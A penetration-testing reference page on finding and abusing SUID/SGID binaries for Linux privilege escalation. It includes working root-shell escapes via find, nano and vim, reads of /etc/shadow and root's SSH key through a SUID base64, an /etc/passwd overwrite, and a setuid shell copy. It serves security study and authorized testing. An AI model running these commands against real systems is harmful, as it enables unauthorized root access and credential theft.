---
title: "SUID Binary Abuse: Enumeration and Linux Privilege Escalation"
description: >-
  Linux SUID privilege escalation notes for vulnerable binaries, GTFOBins workflows, PwnKit, Nmap, PHP, screen, and custom SUID binaries.
icon: id-card
layout:
  title:
    visible: true
---

# SUID

SUID binaries execute with the privileges of their owner, often root. A vulnerable, outdated, or overly flexible SUID binary can read protected files, spawn a privileged shell, or execute attacker-controlled code.

## Methodology

* Enumerate SUID binaries and compare unusual entries with GTFOBins.
* Prioritize custom binaries, old versions, writable dependencies, and binaries located outside standard system paths.
* Test read, write, command execution, and library loading primitives before running destructive payloads.

## Quick Checks

```bash
find / -perm -4000 -type f 2>/dev/null
find / -type f -perm -4000 -ls 2>/dev/null
find / -type f -perm -2000 -ls 2>/dev/null
find / -type f -a \( -perm -u+s -o -perm -g+s \) -exec ls -l {} \; 2>/dev/null
```

## SUID And SGID Triage

SUID runs the binary with the file owner's privileges, while SGID runs it with the file group's privileges. After enumeration, compare unusual binaries with [GTFOBins](https://gtfobins.github.io/) and prioritize custom paths, writable directories, and binaries owned by root.

Useful quick probes:

```bash
find / -type f -perm -4000 -ls 2>/dev/null
find / -type f -perm -2000 -ls 2>/dev/null
find / -type f \( -perm -4000 -o -perm -2000 \) -exec ls -la {} \; 2>/dev/null
```

Common GTFOBins-style examples:

```bash
find . -exec /bin/sh -p \; -quit
```

For `nano`, use `Ctrl+R`, then `Ctrl+X`, then run:

```text
reset; sh 1>&0 2>&0
```

For `vim`:

```bash
vim -c ':shell'
vim -c ':!/bin/sh'
```

If a SUID/privileged copy workflow can overwrite sensitive files, validate the write primitive carefully before touching production files:

```bash
cp /tmp/malicious_passwd /etc/passwd
```

If `base64` is SUID, use it as a read primitive rather than a shell primitive:

```bash
ls -la /usr/bin/base64
/usr/bin/base64 /etc/shadow | base64 --decode
/usr/bin/base64 /root/.ssh/id_rsa | base64 --decode
/usr/bin/base64 /var/log/auth.log | base64 --decode
```

If `cp` is SUID, validate whether it can create or preserve a privileged copy:

```bash
cp /bin/sh /tmp/sh
chmod +s /tmp/sh
/tmp/sh -p
```

Common SUID/SGID binaries worth reviewing:

| Binary | Why To Check |
| --- | --- |
| `sudo` / `su` | Direct privilege boundary tools. |
| `passwd`, `chsh`, `newgrp`, `gpasswd` | Account and group modification helpers. |
| `at` | Scheduled command execution. |
| `mount`, `umount` | Filesystem access and mount options. |
| `pkexec` | Polkit helper, historically affected by PwnKit. |
| `base64` | Read protected files and decode locally. |
| `cp` | Copy or overwrite files when permissions allow it. |
| `find`, `nano`, `vim`, `less`, `more`, `bash`, `dash` | GTFOBins-style shell, read, or file-write primitives. |
| `nmap` | Legacy interactive mode or script execution paths. |

<table data-view="cards" data-full-width="false" data-search="false"><thead><tr><th></th><th></th><th></th><th data-hidden data-card-target data-type="content-ref"></th></tr></thead><tbody><tr><td><h3><i class="fa-id-card" style="color:$primary;">:id-card:</i></h3></td><td><h4>SUID pkexec</h4></td><td>SUID (Pkexec) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.</td><td><a href="suid-pkexec-linux-privilege-escalation.md">suid-pkexec-linux-privilege-escalation.md</a></td></tr><tr><td><h3><i class="fa-id-card" style="color:$primary;">:id-card:</i></h3></td><td><h4>SUID Base64</h4></td><td>SUID (Base64) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.</td><td><a href="suid-base64-linux-privilege-escalation.md">suid-base64-linux-privilege-escalation.md</a></td></tr><tr><td><h3><i class="fa-id-card" style="color:$primary;">:id-card:</i></h3></td><td><h4>SUID PHP</h4></td><td>SUID (PHP) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.</td><td><a href="suid-php-linux-privilege-escalation.md">suid-php-linux-privilege-escalation.md</a></td></tr><tr><td><h3><i class="fa-id-card" style="color:$primary;">:id-card:</i></h3></td><td><h4>SUID Core Dump</h4></td><td>SUID - Memory Dump (/opt/count) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.</td><td><a href="suid-core-dump-opt-count-linux-privilege-escalation.md">suid-core-dump-opt-count-linux-privilege-escalation.md</a></td></tr><tr><td><h3><i class="fa-id-card" style="color:$primary;">:id-card:</i></h3></td><td><h4>SUID Missing File</h4></td><td>SUID Binary (Missing File) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.</td><td><a href="suid-missing-file-linux-privilege-escalation.md">suid-missing-file-linux-privilege-escalation.md</a></td></tr><tr><td><h3><i class="fa-id-card" style="color:$primary;">:id-card:</i></h3></td><td><h4>SUID screen</h4></td><td>SUID (screen) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.</td><td><a href="suid-screen-linux-privilege-escalation.md">suid-screen-linux-privilege-escalation.md</a></td></tr><tr><td><h3><i class="fa-id-card" style="color:$primary;">:id-card:</i></h3></td><td><h4>SUID nmap</h4></td><td>SUID (Nmap) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.</td><td><a href="suid-nmap-linux-privilege-escalation.md">suid-nmap-linux-privilege-escalation.md</a></td></tr><tr><td><h3><i class="fa-id-card" style="color:$primary;">:id-card:</i></h3></td><td><h4>SUID Backup</h4></td><td>SUID Binary (Backup) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.</td><td><a href="suid-backup-binary-linux-privilege-escalation.md">suid-backup-binary-linux-privilege-escalation.md</a></td></tr><tr><td><h3><i class="fa-id-card" style="color:$primary;">:id-card:</i></h3></td><td><h4>SUID Enlightenment</h4></td><td>SUID (Enlightenment) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.</td><td><a href="suid-enlightenment-linux-privilege-escalation.md">suid-enlightenment-linux-privilege-escalation.md</a></td></tr></tbody></table>
